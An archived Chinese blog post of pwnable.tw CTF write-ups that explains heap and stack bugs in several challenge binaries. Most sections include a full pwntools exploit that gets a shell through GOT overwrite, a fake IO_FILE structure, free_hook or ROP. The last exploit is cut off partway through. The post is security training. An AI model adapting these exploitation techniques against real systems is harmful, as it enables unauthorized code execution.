---
title: pwnable.tw刷题记录
author: abf1ag
blog_name: ABf1ag's blog
blog_url: https://abf1ag.github.io/
source_url: https://abf1ag.github.io/2021/10/21/pwnable-tw-shua-ti-ji-lu
published_at: '2021-10-21'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags: []
summary: 这个题实现了一个双向列表的插入和删除操作，实话实说这个题是真的绕。 这个题的漏洞在于栈的地址被写入到了堆上，且栈的区域可控。如下图所示，并没有申请一个堆块而是直接利用栈中的区域作为堆块被插入到了链表中。（后面都将这块栈区域命名为v2）
  又因为当checkout函数执行结束后会释放掉栈帧，其他和他同级的函数被调用时重复使...
license: 版权归原作者所有
content_hash: sha256:6053056638fe33547158eb9db2d8ec91ec67933b475ab79792aa9c29faa10b2b
---

> **原文标题**：pwnable.tw刷题记录
> **作者 / 博客**：abf1ag（[ABf1ag's blog](https://abf1ag.github.io/)）
> **原文链接**：<https://abf1ag.github.io/2021/10/21/pwnable-tw-shua-ti-ji-lu>
> **发布日期**：2021-10-21 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## pwnable.tw刷题记录

### 1.applestore(假unlink劫持ebp)

这个题实现了一个双向列表的插入和删除操作，实话实说这个题是真的绕。

这个题的漏洞在于栈的地址被写入到了堆上，且栈的区域可控。如下图所示，并没有申请一个堆块而是直接利用栈中的区域作为堆块被插入到了链表中。（后面都将这块栈区域命名为v2）

![image-20211021223113162](https://abf1ag.github.io/.io//image-20211021223113162.png)

又因为当checkout函数执行结束后会释放掉栈帧，其他和他同级的函数被调用时重复使用到其栈帧，所以说我们可以控制这一块栈区域。

因为v2距离ebp的距离为0x20。且其同级函数cart()或dele()他们的buf变量也距离ebp为0x20，所以我们可以通过写入这两个函数的buf变量来改变被插入链表中的v2的值。

![image-20211021224313910](https://abf1ag.github.io/.io//image-20211021224313910.png)

可以看见buf是my_read函数的参数，因此我们可以利用my_read函数来修改v2的fd指针和bk指针。到这里后我原本的思路是将fd指针写入system的地址，bk指针写入atoi_got-8的地址。但是发现system地址并不在可写段上，所以在进行dele操作时会报错。

dele操作如下图所示，先找到要删除的chunk（victim）的bk指针所指向的bck，也就是`bck=victim->bk`,然后`bck->fd=victim->fd`,接着`victim->fd->bk=bck`这样victim就脱离了双向列表。

![image-20211022154110982](https://abf1ag.github.io/.io//image-20211022154110982.png)

报错后，就傻了，想不到绕过的方法了，看了别人的wp后我只能说绝！

思路就是劫持ebp，使ebp的值变为atoi_got+0x22这样当执行dele操作时，buf变量的位置就会变为ebp-0x22也就是atoi_got+0x22-0x22，因此就可以改写atoi的got表。

完整exp：

```
from pwn import *
#io=process('./applestore')
io=remote('chall.pwnable.tw', 10104)
elf=ELF('./applestore')
#libc=elf.libc
libc=ELF('./libc_32.so.6')
context.log_level='debug'

read_got=elf.got['read']
atoi_plt=elf.plt['atoi']
atoi_got=elf.got['atoi']

def ls():
	io.sendlineafter('> ','1')

def add(num):
	io.sendlineafter('> ','2')
	io.sendlineafter('Number> ',str(num))

def dele(num):
	io.sendlineafter('> ','3')
	io.sendlineafter('Item Number> ',num)

def cart(context):
	io.sendlineafter('> ','4')
	io.sendafter('ok? (y/n) > ',context)

def checkout():
	io.sendlineafter('> ','5')
	io.sendlineafter('ok? (y/n) > ','y')

def exp():
	for i in range(6):
		add(1)
	for i in range(20):
		add(2)

	checkout()
	cart('y'+'\x00'+p32(read_got)+p32(1)+p32(0))
	read=u32(io.recvuntil('\xf7')[-4:])
	libc_base=read-libc.symbols['read']
	print('libc_base',hex(libc_base))
	system=libc.symbols['system']+libc_base
	environ=libc.symbols['_environ']+libc_base
	cart('y\x00'+p32(environ)+p32(1)+p32(0))
	io.recvuntil('27: ')
	stack=u32(io.recv(4))-0x104-8
	print('stack',hex(stack))

	#gdb.attach(io)
	dele('27\x00\x00\x00\x00'+p32(1)+p32(atoi_got+0x22)+p32(stack))
	io.sendlineafter('> ',p32(system)+';/bin/sh\x00')
	io.interactive()
exp()
```

在这里还有一个小知识点就是atoi()不会识别\x00之后的字符。

### 2.re-alloc(realloc的妙用)

首先我们回顾一下realloc函数的用法：

realloc 函数可以身兼 malloc 和 free 两个函数的功能 .。

- 当realloc(ptr,size)的size不等于ptr的size时
  - 如果申请size>原来size
    - 如果chunk与top chunk相邻，直接扩展这个chunk到新size大小
    - 如果chunk与top chunk不相邻，相当于free(ptr),malloc(new_size)
  - 如果申请size<原来size
    - 如果相差不足以容得下一个最小chunk(64位下32个字节，32位下16个字节)，则保持不变
    - 如果相差可以容得下一个最小chunk，则切割原chunk为两部分，free掉后一部分
- 当realloc(ptr,size)的size等于0时，相当于free(ptr)，且返回0。
- 当realloc(ptr,size)的size等于ptr的size，不进行任何操作

这个题的漏洞点就在于当我们输入size为0的时候，chunk被free掉，但由于有`if（！v3）`这个判断，所以堆指针并不会被置0，即存在uaf漏洞。

![image-20211025191339484](https://abf1ag.github.io/.io//image-20211025191339484.png)

因为是libc-2.29版本，所以有tcache，可以直接将chunk释放掉后更改atoll函数的got表。在这里我们将其改为printf函数的plt地址，这样就会造成一个格式化字符串漏洞，我们可以利用其来泄露出libc_base，并且printf的返回值是他打印出的字符数，就可以控制index了。最后将atoll的got表改为system函数的地址即可。

因为将atoll的got表改为printf的plt地址后，只能操作index=1的chunk，并且只能申请0x20大小的chunk，因此为了方便我们需要在最开始将tcache的0x20大小的位置布置好为atoll的got地址，这样泄露出地址后才能直接申请0x20大小的chunk改其got表，拿到shell。

exp：

```
from pwn import *
#io=process('./re-alloc')
io=remote('chall.pwnable.tw' ,10106)
context.log_level='debug'
elf=ELF('./re-alloc')
libc=elf.libc
heap=0x4040b0
atoll_got=elf.got['atoll']
printf_plt=elf.plt['printf']
printf_got=elf.got['printf']

def add(index,size,context):
	io.sendlineafter('Your choice: ','1')
	io.sendlineafter('Index:',str(index))
	io.sendlineafter('Size:',str(size))
	io.sendafter('Data:',context)

def readd(index,size,context):
	io.sendlineafter('Your choice: ','2')
	io.sendlineafter('Index:',str(index))
	io.sendlineafter('Size:',str(size))
	io.sendafter('Data:',context)

def redele(index,size):
	io.sendlineafter('Your choice: ','2')
	io.sendlineafter('Index:',str(index))
	io.sendlineafter('Size:',str(size))

def dele(index):
	io.sendlineafter('Your choice: ','3')
	io.sendlineafter('Index:',str(index))

def exp():
	add(0,0x10,'a')
	redele(0,0)
	readd(0,0x10,p64(atoll_got))
	add(1,0x10,'b'*0x10)
	readd(0,0x20,'c'*0x10)
	dele(0)
	readd(1,0x20,'d'*0x10)
	dele(1)

	add(0,0x68,'a')
	add(1,0x68,'a')
	dele(0)
	redele(1,0)
	readd(1,0x68,p64(atoll_got))
	add(0,0x68,'a'*0x68)
	readd(0,0x78,'b'*0x60)
	dele(0)
	readd(1,0x68,'\x00'*0x10)
	add(0,0x68,p64(printf_plt))
	#gdb.attach(io)
	io.sendlineafter('Your choice: ','3')
	io.sendlineafter('Index:','1\x00')

	io.sendlineafter('Your choice: ','3')
	io.sendlineafter('Index:','%21$p')
	libc_start_main=int(io.recv(14),16)-235
	libc_base=libc_start_main-libc.symbols['__libc_start_main']
	print('libc_base',hex(libc_base))
	system=libc_base+libc.symbols['system']
	atoll=libc_base+libc.symbols['atoll']

	io.sendlineafter('Your choice: ','1')
	io.sendafter('Index:','a\x00')
	io.sendafter('Size:','a'*0x10)
	io.sendafter('Data:',p64(system))
	io.sendlineafter('Your choice: ','1')
	io.sendafter('Index:','/bin/sh\x00')
	io.interactive()

exp()
```

### 3.tcache_tear(fakechunk构造需要连续三个)

这个题有两个漏洞点，一个在free后指针没有置0，另一个在申请一个后，对堆进行写操作时有`size-16`,只要size小于16就会造成堆溢出。在做题的时候我只用到了第一个漏洞。

![image-20211026204705480](https://abf1ag.github.io/.io//image-20211026204705480.png)

![image-20211026204945871](https://abf1ag.github.io/.io//image-20211026204945871.png)

因为是libc-2.27-3ubuntu1，并没有打补丁，所以tcache并不会检查doublefree，所以我们先申请一个chunk然后free两次，在申请一个相同大小的chunk，就可以控制freechunk中的fd指针。

![image-20211026205228948](https://abf1ag.github.io/.io//image-20211026205228948.png)

我们发现show操作只能输出bss段上的值，所以我们要将堆块申请到bss段上。我们先输入name为`p64(0)+p64(0x421)`先构造出chunk头。接着将freechunk的fd指针指向bss+0x10（因为tcache指向chunk+0x10）。因为我们是要准备free掉这个0x420大小的chunk，所以必须得在他下面写入`p64(0)+p64(0x21)`,然后在free，但这时候却报错了，错误提示如下：

![image-20211026210706201](https://abf1ag.github.io/.io//image-20211026210706201.png)

查看源码发现会检查nextchunk的下一个chunk的inuse位，如果为0则会向前合并，并且调用unlink函数，而libc-2.27相对于libc-2.23来说增加了`if (__builtin_expect (chunksize(P) != prev_size (next_chunk(P)), 0))`对prevsize的检查。所以我们必须在nextchunk下也写入`p64(0)+p64(0x21)`这样大小为0x420的chunk才能被放入unsortedbin中。

```
    /* consolidate backward */
    if (!prev_inuse(p)) {
      prevsize = prev_size (p);
      size += prevsize;
      p = chunk_at_offset(p, -((long) prevsize));
      unlink(av, p, bck, fwd);
    }
    if (nextchunk != av->top) {
      /* get and clear inuse bit */
      nextinuse = inuse_bit_at_offset(nextchunk, nextsize);
      /* consolidate forward */
      if (!nextinuse) {
	unlink(av, nextchunk, bck, fwd);
	size += nextsize;
      } else
	clear_inuse_bit_at_offset(nextchunk, 0);

	/* Take a chunk off a bin list */
#define unlink(AV, P, BK, FD) {                                            \
    if (__builtin_expect (chunksize(P) != prev_size (next_chunk(P)), 0))      \
      malloc_printerr ("corrupted size vs. prev_size");			      \
    FD = P->fd;								      \
    BK = P->bk;								      \
    if (__builtin_expect (FD->bk != P || BK->fd != P, 0))		      \
      malloc_printerr ("corrupted double-linked list");			      \
    else {								      \
        FD->bk = BK;							      \
        BK->fd = FD;							      \
        if (!in_smallbin_range (chunksize_nomask (P))			      \
            && __builtin_expect (P->fd_nextsize != NULL, 0)) {		      \
	    if (__builtin_expect (P->fd_nextsize->bk_nextsize != P, 0)	      \
		|| __builtin_expect (P->bk_nextsize->fd_nextsize != P, 0))    \
	      malloc_printerr ("corrupted double-linked list (not small)");   \
            if (FD->fd_nextsize == NULL) {				      \
                if (P->fd_nextsize == P)				      \
                  FD->fd_nextsize = FD->bk_nextsize = FD;		      \
                else {							      \
                    FD->fd_nextsize = P->fd_nextsize;			      \
                    FD->bk_nextsize = P->bk_nextsize;			      \
                    P->fd_nextsize->bk_nextsize = FD;			      \
                    P->bk_nextsize->fd_nextsize = FD;			      \
                  }							      \
              } else {							      \
                P->fd_nextsize->bk_nextsize = P->bk_nextsize;		      \
                P->bk_nextsize->fd_nextsize = P->fd_nextsize;		      \
              }								      \
          }								      \
      }									      \
}
```

然后就能泄露libc的基地址了，打free_hook拿shell

exp：

```
from pwn import *
io=process('./tcache_tear')
#io=remote('chall.pwnable.tw' ,10207)
context.log_level='debug'
heap=0x602060
elf=ELF('./tcache_tear')
libc=elf.libc

def add(size,content):
	io.sendlineafter('choice :','1')
	io.sendlineafter('Size:',str(size))
	io.sendlineafter('Data:',content)

def dele():
	io.sendlineafter('choice :','2')

def show():
	io.sendlineafter('choice :','3')

def exp():
	io.sendlineafter('Name:',p64(0)+p64(0x421))
	add(0x78,'a')
	dele()
	dele()
	add(0x78,p64(heap+0x420))
	add(0x78,'a')
	add(0x78,p64(0)+p64(0x21))#+p64(0)+p64(0)+p64(0)+p64(0x21))
	add(0x68,'a')
	dele()
	dele()
	add(0x68,p64(heap+0x10))
	add(0x68,'a')
	add(0x68,'heap')
	gdb.attach(io)
	dele()
	show()
	malloc_hook=u64(io.recvuntil('\x7f')[-6:].ljust(8,'\x00'))-96-16
	libc_base=malloc_hook-libc.symbols['__malloc_hook']
	print('libc_base',hex(libc_base))
	free_hook=libc_base+libc.symbols['__free_hook']
	system=libc_base+libc.symbols['system']

	add(0x38,'a')
	dele()
	dele()
	add(0x38,p64(free_hook-8))
	add(0x38,'a')
	add(0x38,'/bin/sh\x00'+p64(system))
	dele()
	io.interactive()
exp()
```

### 4.seethefile（伪造IO_FILE结构体）

这个题实现了一个可以读取并输出服务器上的任意文件的功能。漏洞点在退出时的scanf(“%s”,name)这里没有对长度进行限制可以溢出，可以覆盖掉fp这个IO_FILE指针，我们只需要伪造一个IO_FILE结构就行。

![image-20211027214805158](https://abf1ag.github.io/.io//image-20211027214805158.png)

![image-20211027215049499](https://abf1ag.github.io/.io//image-20211027215049499.png)

fopen函数的操作简单概括就是：

- 使用 malloc 分配 FILE 结构
- 设置 FILE 结构的 vtable
- 初始化分配的 FILE 结构
- 将初始化的 FILE 结构链入 FILE 结构链表中
- 调用系统调用打开文件

fclose函数的源码如下：

```
int
_IO_new_fclose (_IO_FILE *fp)
{
  int status;

  CHECK_FILE(fp, EOF);

#if SHLIB_COMPAT (libc, GLIBC_2_0, GLIBC_2_1)
  /* We desperately try to help programs which are using streams in a
     strange way and mix old and new functions.  Detect old streams
     here.  */
  if (_IO_vtable_offset (fp) != 0)
    return _IO_old_fclose (fp);
#endif

  /* First unlink the stream.  */
  if (fp->_IO_file_flags & _IO_IS_FILEBUF)//_IO_IS_FILEBUF的值为0x2000
    _IO_un_link ((struct _IO_FILE_plus *) fp);

  _IO_acquire_lock (fp);
  if (fp->_IO_file_flags & _IO_IS_FILEBUF)
    status = _IO_file_close_it (fp);
  else
    status = fp->_flags & _IO_ERR_SEEN ? -1 : 0;
  _IO_release_lock (fp);
  _IO_FINISH (fp);
  if (fp->_mode > 0)
    {
#if _LIBC
      /* This stream has a wide orientation.  This means we have to free
	 the conversion functions.  */
      struct _IO_codecvt *cc = fp->_codecvt;

      __libc_lock_lock (__gconv_lock);
      __gconv_release_step (cc->__cd_in.__cd.__steps);
      __gconv_release_step (cc->__cd_out.__cd.__steps);
      __libc_lock_unlock (__gconv_lock);
#endif
    }
  else
    {
      if (_IO_have_backup (fp))
	_IO_free_backup_area (fp);
    }
  if (fp != _IO_stdin && fp != _IO_stdout && fp != _IO_stderr)
    {
      fp->_IO_file_flags = 0;
      free(fp);
    }

  return status;
}
```

可以看见fclose函数将会调用`_IO_FINISH (fp)`函数，其存在于vtable需表中，而vtable就存在于_IO_FILE_plus中。

```
struct _IO_FILE_plus
{
  _IO_FILE file;
  const struct _IO_jump_t *vtable;
};
```

我们在构造_IO_FILE结构体主要就是伪造一个vtable表，将_IO_FINISH()覆盖为system的值即可。

现在我们需要先泄露出libc的基地址，因为可以读取并输出任意文件，而libc等文件信息一般被放在/proc//maps中，这里的pid替换为self。因此我们读取他就可以拿到libc的基地址。

从源码中我们可以看出如果_IO_file_flags&0x2000=0就可以绕过前面两个if直接执行_IO_FINISH函数。因此我们只要把_IO_file_flags的值覆盖为满足条件的值即可，且不能有\x00，不然将无法执行后面的；sh\x00。

![image-20211027221010581](https://abf1ag.github.io/.io//image-20211027221010581.png)

exp：

```
from pwn import *
#io=process('./seethefile')
io=remote('chall.pwnable.tw' ,10200)
elf=ELF('./seethefile')
libc=ELF('./libc_32.so.6')
#libc=elf.libc
context.log_level='debug'

def opens(filename):
	io.recvuntil('Your choice :')
	io.sendline('1')
	io.sendlineafter('What do you want to see :',filename)

def reads():
	io.sendlineafter('Your choice :','2')

def writes():
	io.sendlineafter('Your choice :','3')

def closes():
	io.sendlineafter('Your choice :','4')

def exp():
	opens('/proc/self/maps')
	reads()
	writes()
	io.recvline()
	io.recvline()
	io.recvline()
	heap_addr=int(io.recv(8),16)+0x1010
	io.recvline()
	libc_base=int(io.recv(8),16)+0x1000
	print('heap_addr',hex(heap_addr))
	print('libc_base',hex(libc_base))
	system=libc_base+libc.symbols['system']

	io.sendlineafter('Your choice :','5')
	payload='a'*0x20+p32(0x804b290)+p32(0)*3
	payload+=p32(0xFBAD1C58)+';sh\x00'+p32(heap_addr+0x560)+p32(heap_addr+0x160)*5
	payload+=p32(heap_addr+0x560)+p32(0)*4
	payload+=p32(libc_base+libc.symbols['_IO_2_1_stderr_'])+p32(3)
	payload+=p32(0)*3+p32(heap_addr+0x98)+p32(0xffffffff)*2
	payload+=p32(0)+p32(heap_addr+0xa4)+p32(0)*3+p32(0xffffffff)
	payload+=p32(0)*10+p32(0x804b290+0xb8)+p64(0)*4
	payload+=p32(0)*2+p32(system)
	#gdb.attach(io)
	io.sendlineafter('name :',payload)

	io.interactive()
exp()
```

### 5.Death Note(alpha_shellcode的编写)

可以看见v1是int类型，因此当v1为负数时，就可以修改got表。

![image-20211028194544373](https://abf1ag.github.io/.io//image-20211028194544373.png)

因此将堆指针覆盖掉free的got地址，然后调用free函数时eip就直接跳转到堆上执行，因此我们只需要在堆上写shellcode即可。

但这里有个检查，shellcode必须是可显示字符。

![image-20211028203053901](https://abf1ag.github.io/.io//image-20211028203053901.png)

这种shellcode被称为alpha_shellcode,写这种shellcode有两种方法，一种是用alpha3这个工具写，但写出的shellcode太长需要两百多字节，所以在这里我们考虑第二种方法手写。

网上有大佬将可以用到的汇编指令都罗列了下来，如下：

```
1.数据传送:
push/pop eax…
pusha/popa

2.算术运算:
inc/dec eax…
sub al, 立即数
sub byte ptr [eax… + 立即数], al dl…
sub byte ptr [eax… + 立即数], ah dh…
sub dword ptr [eax… + 立即数], esi edi
sub word ptr [eax… + 立即数], si di
sub al dl…, byte ptr [eax… + 立即数]
sub ah dh…, byte ptr [eax… + 立即数]
sub esi edi, dword ptr [eax… + 立即数]
sub si di, word ptr [eax… + 立即数]

3.逻辑运算:
and al, 立即数
and dword ptr [eax… + 立即数], esi edi
and word ptr [eax… + 立即数], si di
and ah dh…, byte ptr [ecx edx… + 立即数]
and esi edi, dword ptr [eax… + 立即数]
and si di, word ptr [eax… + 立即数]

xor al, 立即数
xor byte ptr [eax… + 立即数], al dl…
xor byte ptr [eax… + 立即数], ah dh…
xor dword ptr [eax… + 立即数], esi edi
xor word ptr [eax… + 立即数], si di
xor al dl…, byte ptr [eax… + 立即数]
xor ah dh…, byte ptr [eax… + 立即数]
xor esi edi, dword ptr [eax… + 立即数]
xor si di, word ptr [eax… + 立即数]

4.比较指令:
cmp al, 立即数
cmp byte ptr [eax… + 立即数], al dl…
cmp byte ptr [eax… + 立即数], ah dh…
cmp dword ptr [eax… + 立即数], esi edi
cmp word ptr [eax… + 立即数], si di
cmp al dl…, byte ptr [eax… + 立即数]
cmp ah dh…, byte ptr [eax… + 立即数]
cmp esi edi, dword ptr [eax… + 立即数]
cmp si di, word ptr [eax… + 立即数]

5.转移指令:
push 56h
pop eax
cmp al, 43h
jnz lable

<=> jmp lable

6.交换al, ah
push eax
xor ah, byte ptr [esp] // ah ^= al
xor byte ptr [esp], ah // al ^= ah
xor ah, byte ptr [esp] // ah ^= al
pop eax

7.清零:
push 44h
pop eax
sub al, 44h ; eax = 0

push esi
push esp
pop eax
xor [eax], esi ; esi = 0

8.构造int 80
#ebx=0
push ebx
pop eax
dec eax
xor [ecx+0x51],al
```

因此，我们就可以利用这些指令写出我们的shellcode

exp如下：

```
from pwn import *
#io=process('./death_note')
io=remote('chall.pwnable.tw' ,10201)
context.log_level='debug'

def add(index,name):
	io.sendlineafter('Your choice :','1')
	io.sendlineafter('Index :',str(index))
	io.sendlineafter('Name :',name)

def show(index):
	io.sendlineafter('Your choice :','2')
	io.sendlineafter('Index :',str(index))

def dele(index):
	io.sendlineafter('Your choice :','3')
	io.sendlineafter('Index :',str(index))

def exp():
	payload='''
	#eax初始就有堆的地址
	xor al,0x77;
	inc eax;
	push eax;
	pop ecx;
	xor al,0x20;
	push eax;
	pop edx;
	xor al,0x20;
	dec eax;
	xor al,0x77;

	xor [eax+0x26],cl;
	xor [eax+0x27],dl;
	xor al,0x58;
	push eax;
	pop ebx;
	push 0x56;
	pop eax;
	sub al,0x56;
	push eax;
	pop ecx;
	push eax;
	pop edx;
	push 0x2c;
	pop eax;
	sub al,0x21;
	'''
	payload=asm(payload)+'\x4d\x20'
	payload+='/bin/sha'*4+'/bin/sh'
	print(len(payload))
	add(-19,payload)
	#gdb.attach(io)
	dele(-19)

	io.interactive()
exp()
```

### 7.Spirited Away

这个题的代码虽然少，但是漏洞隐藏的却很深，我前前后后读了很多遍代码，主函数如下，我发现只对nbytes和v3只进行了一次赋值，这样很容易修改他俩的值，如果能修改就好了，然后看要怎么才能修改他们，很自然的就往v1数组看去，发现他的大小只有56，但存储的字符出去数字就有55的长度，说明只能存储一位数的数字，如果有两位甚至三位数字就会溢出。

```
int survey()
{
  char v1[56]; // [esp+10h] [ebp-E8h] BYREF
  size_t nbytes; // [esp+48h] [ebp-B0h]
  size_t v3; // [esp+4Ch] [ebp-ACh]
  char s[80]; // [esp+50h] [ebp-A8h] BYREF
  int v5; // [esp+A0h] [ebp-58h] BYREF
  void *buf; // [esp+A4h] [ebp-54h]
  char v7[80]; // [esp+A8h] [ebp-50h] BYREF

  nbytes = 0x3C;
  v3 = 0x50;
LABEL_2:
  memset(s, 0, sizeof(s));
  buf = malloc(0x3Cu);
  printf("\nPlease enter your name: ");
  fflush(stdout);
  read(0, buf, nbytes);
  printf("Please enter your age: ");
  fflush(stdout);
  __isoc99_scanf("%d", &v5);
  printf("Why did you came to see this movie? ");
  fflush(stdout);
  read(0, v7, v3);
  fflush(stdout);
  printf("Please enter your comment: ");
  fflush(stdout);
  read(0, s, nbytes);
  ++cnt;
  printf("Name: %s\n", (const char *)buf);
  printf("Age: %d\n", v5);
  printf("Reason: %s\n", v7);
  printf("Comment: %s\n\n", s);
  fflush(stdout);
  sprintf(v1, "%d comment so far. We will review them as soon as we can", cnt);
  puts(v1);
  puts(&::s);
  fflush(stdout);
  if ( cnt > 199 )
  {
    puts("200 comments is enough!");
    fflush(stdout);
    exit(0);
  }
  while ( 1 )
  {
    printf("Would you like to leave another comment? <y/n>: ");
    fflush(stdout);
    read(0, &choice, 3u);
    if ( choice == 89 || choice == 121 )
    {
      free(buf);
      goto LABEL_2;
    }
    if ( choice == 78 || choice == 110 )
      break;
    puts("Wrong choice.");
    fflush(stdout);
  }
  puts("Bye!");
  return fflush(stdout);
}
```

当cnt为两位数时，那么’\x00’将会覆盖nbytes，当cnt为三位数时，那么’n‘也就是’\x6e‘将会覆盖nbytes，这时就可以溢出来覆盖堆指针buf了。

接下来需要思考将堆指针指向哪，由于free之后立马又malloc了，因此可以在栈上伪造chunk，然后再申请回来，v7离ebp最近，同时我们也可以控制v7的数据，在v7中伪造chunk，然后再利用堆溢出，这样就能改写返回地址了。因为是libc-2.23，unlink操作中没有判断netxchunk的nextchunk，因此我们只需要在fakechunk下写上p32(0)+p32(0x11)就绕过，使栈上的chunk被放入fastbin中。

```
#define unlink(AV, P, BK, FD) {                                            \
    FD = P->fd;								      \
    BK = P->bk;								      \
    if (__builtin_expect (FD->bk != P || BK->fd != P, 0))		      \
      malloc_printerr (check_action, "corrupted double-linked list", P, AV);  \
    else {								      \
        FD->bk = BK;							      \
        BK->fd = FD;							      \
        if (!in_smallbin_range (P->size)				      \
            && __builtin_expect (P->fd_nextsize != NULL, 0)) {		      \
	    if (__builtin_expect (P->fd_nextsize->bk_nextsize != P, 0)	      \
		|| __builtin_expect (P->bk_nextsize->fd_nextsize != P, 0))    \
	      malloc_printerr (check_action,				      \
			       "corrupted double-linked list (not small)",    \
			       P, AV);					      \
            if (FD->fd_nextsize == NULL) {				      \
                if (P->fd_nextsize == P)				      \
                  FD->fd_nextsize = FD->bk_nextsize = FD;		      \
                else {							      \
                    FD->fd_nextsize = P->fd_nextsize;			      \
                    FD->bk_nextsize = P->bk_nextsize;			      \
                    P->fd_nextsize->bk_nextsize = FD;			      \
                    P->bk_nextsize->fd_nextsize = FD;			      \
                  }							      \
              } else {							      \
                P->fd_nextsize->bk_nextsize = P->bk_nextsize;		      \
                P->bk_nextsize->fd_nextsize = P->fd_nextsize;		      \
              }								      \
          }								      \
      }									      \
}
```

exp：

```
from pwn import *
#io=process('./spirited_away')
io=remote('chall.pwnable.tw' ,10204)
elf=ELF('./spirited_away')
#libc=elf.libc
libc=ELF('./libc_32.so.6')
main=elf.symbols['main']
ret=0x0804841e
context.log_level='debug'

def survey(name,age,content,comment,choice):
	io.recvuntil(' name: ',timeout=1)
	io.send(name)
	io.recvuntil('age: ',timeout=1)
	io.sendline(str(age))
	io.recvuntil('movie? ',timeout=1)
	io.send(content)
	io.recvuntil('comment: ',timeout=1)
	io.send(comment)
	io.recvuntil('comment? <y/n>: ',timeout=1)
	io.sendline(choice)

def survey2(age,content,choice):
	io.recvuntil('age: ',timeout=1)
	io.sendline(str(age))
	io.recvuntil('movie? ',timeout=1)
	io.send(content)
	io.recvuntil('comment? <y/n>: ',timeout=1)
	io.sendline(choice)

def exp():
	io.recvuntil(' name: ')
	io.send('a'*0x3c)
	io.recvuntil('age: ')
	io.sendline(str(20))
	io.recvuntil('movie? ')
	io.send('b'*0x38)
	io.recvuntil('comment: ')
	io.send('c'*0x3c)
	io.recvuntil('b'*0x38)
	stack=u32(io.recv(4))-0x48-0x88+8
	io.recv(4)
	fflush=u32(io.recv(4))-11
	libc_base=fflush-libc.symbols['fflush']
	print('libc_base',hex(libc_base))
	print('stack',hex(stack))
	system=libc_base+libc.symbols['system']
	binsh=libc_base+libc.search('/bin/sh').next()
	exit=libc_base+libc.symbols['_exit']
	io.sendlineafter('comment? <y/n>: ','y')

	for i in range(9):
		sleep(0.1)
		survey('a'*0x3c,20,p32(0)+p32(0x41)+p32(0)*0xe+p32(0)+p32(0x11)+p32(0)*3+p32(0x11),'c'*0x3c,'y')
	for i in range(90):
		sleep(0.1)
		survey2(20,'a','y')
	print('stack',hex(stack))
	survey('f1ag',20,'A','a'*80+p32(1)+p32(stack+0x60),'y')
	io.sendafter(' name: ','sh\x00\x00'+'a'*0x44+p32(stack)+p32(system)+p32(main)+p32(binsh),timeout=0.1)
	io.sendlineafter('age: ',str(20))
	io.sendafter('movie? ','A')
	io.sendafter('comment: ','a')
	#gdb.attach(io)
	io.sendlineafter('comment? <y/n>: ','n')
	io.interactive()
exp()
```

### 8.BabyStack

这个题是我做到现在为止用到的技巧最多的一次，下面我们来逐一分析。

题目代码挺少，逻辑也挺简单,我们需要注意copy函数中的strcpy函数，**我们知道strcpy函数遇到’\x00’才会停止，如果栈上数据都被填满，那么复制给a1后就会造成溢出**。

那么我们如何使栈被填满呢？我们可以看到**copy的参数src[128]和login的参数s[128]使用的是相同的栈地址**，并且中间也没有其他函数会改变其栈的内容，所以我们可以填满login中的s[128]，这样在使用copy函数后就会造成溢出，覆盖掉返回地址。

```
int __fastcall copy(char *a1)
{
  char src[128]; // [rsp+10h] [rbp-80h] BYREF

  printf("Copy :");
  reads((unsigned __int8 *)src, 0x3Fu);
  strcpy(a1, src);
  return puts("It is magic copy !");
}

int __fastcall login(const char *a1)
{
  size_t v1; // rax
  char s[128]; // [rsp+10h] [rbp-80h] BYREF

  printf("Your passowrd :");
  reads((unsigned __int8 *)s, 0x7Fu);
  v1 = strlen(s);
  if ( strncmp(s, a1, v1) )
    return puts("Failed !");
  state = 1;
  return puts("Login Success !");
}

__int64 __fastcall main(__int64 a1, char **a2, char **a3)
{
  _QWORD *v3; // rcx
  __int64 v4; // rdx
  char v6[64]; // [rsp+0h] [rbp-60h] BYREF
  __int64 buf[2]; // [rsp+40h] [rbp-20h] BYREF
  char v8[16]; // [rsp+50h] [rbp-10h] BYREF

  init();
  random = open("/dev/urandom", 0);
  read(random, buf, 0x10uLL);
  v3 = addr;
  v4 = buf[1];
  *(_QWORD *)addr = buf[0];
  v3[1] = v4;
  close(random);
  while ( 1 )
  {
    write(1, ">> ", 3uLL);
    _read_chk(0LL, v8, 16LL, 16LL);
    if ( v8[0] == '2' )
      break;
    if ( v8[0] == '3' )
    {
      if ( state )
        copy(v6);
      else
LABEL_13:
        puts("Invalid choice");
    }
    else
    {
      if ( v8[0] != '1' )
        goto LABEL_13;
      if ( state )
        state = 0;
      else
        login(buf);
    }
  }
  if ( !state )
    exit(0);
  memcmp(buf, addr, 0x10uLL);
  return 0LL;
}
```

但由于程序保护全开，且没有能够输出栈上的值的功能，所以很难直接泄露出libc_base等其他地址。但我们发现**login函数中有strncmp()，他比较的是a1和s是否相同也就是buf和s是否相同，s是我们的输入可控，buf可以利用前面的溢出，将栈上的值复制到buf及之后，并且可以比较的长度范围为0~0x7f，也就是说我们可以泄露0x7f大小的栈内的值，因此就可以拿到libc_base。**

我们需要输入正确的密码才能使用copy函数，但密码是个随机数，虽然可以利用strncmp()函数爆破，**但因为发现有strlen()函数，我们输入第一个字节为’\x00’，这样strlen()会返回0，就可以直接绕过strncmp()。**

一开始我没有发现canary在哪，执行到最后爆出canary错误，**查看汇编可以看到memcmp比较后，如果不为0则跳转到__stacj_chk_fail函数报错，因为memcmp()是不存在’\x00’截断的，所以需要我们必须爆破出密码。**

![image-20211103201504616](https://abf1ag.github.io/.io//image-20211103201504616.png)

最后，在写rop的时候，**需要用到p64()但发现p64()存在’\x00’，会截断，因此我采取从后往前写的措施，即先将最后的system的函数地址写入栈中，然后利用strcpy()函数会复值’\x00’的特性将p64的高两位地址置0**，这样就能成功的写入rop。

exp如下：

```
from pwn import *
#io=process('./babystack')
io=remote('chall.pwnable.tw' ,10205)
elf=ELF('./babystack')
#libc=elf.libc
libc=ELF('./libc_64.so.6')
context.log_level='debug'
context.arch='amd64'

def login(password):
	io.sendlineafter('>> ','1')
	io.sendafter('passowrd :',password)

def login2():
	io.sendlineafter('>> ','1')

def copy(content):
	io.sendlineafter('>> ','3')
	io.sendafter('Copy :',content)

def exp():

	login('\x00'+'a'*0x3f)

	copy('a'*0x3e+'\x00')
	canary=''
	for j in range(0x10):
		login2()
		for i in range(0xff):
			if i == 10 or i == 0:
				continue
